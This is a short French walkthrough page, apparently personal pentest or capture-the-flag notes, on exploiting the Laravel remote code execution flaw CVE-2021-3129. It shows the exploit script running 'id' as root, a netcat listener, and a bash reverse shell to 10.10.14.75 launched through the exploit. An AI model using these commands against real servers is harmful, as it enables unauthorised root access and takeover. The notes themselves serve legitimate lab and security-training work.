---
icon: laravel
---

# Laravel

## Exploitation de Laravel CMS (CVE-2021-3129)

{% embed url="https://github.com/0x0d3ad/CVE-2021-3129" %}

<figure><img src="../.gitbook/assets/image (678).png" alt=""><figcaption></figcaption></figure>

#### Exécution de commandes arbitraires

Nous exploitons la vulnérabilité CVE-2021-3129 pour exécuter des commandes arbitraires sur le serveur. Tout d'abord, nous testons l'exécution en lançant la commande `id` :

```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'id'
```

La sortie confirme que nous avons les privilèges root.

<figure><img src="../.gitbook/assets/{55509709-B678-488F-B911-350B40351CAE}.png" alt=""><figcaption></figcaption></figure>

### Obtention d'un accès interactif (shell inversé)

Pour obtenir un shell interactif, nous configurons un listener sur le port 443 :

```bash
nc -nvlp 443
```

Ensuite, nous exécutons une reverse shell sur la cible en utilisant l'exploit :

{% code overflow="wrap" %}
```bash
python3 CVE-2021-3129.py http://0.0.0.0:8000/ --cmd 'bash -c "bash -i >&/dev/tcp/10.10.14.75/443 0>&1"'
```
{% endcode %}

Nous obtenons alors un accès root sur la machine cible.

<figure><img src="../.gitbook/assets/{7D8A6B14-4811-4503-AB7E-6CCAA2692F23}.png" alt=""><figcaption></figcaption></figure>
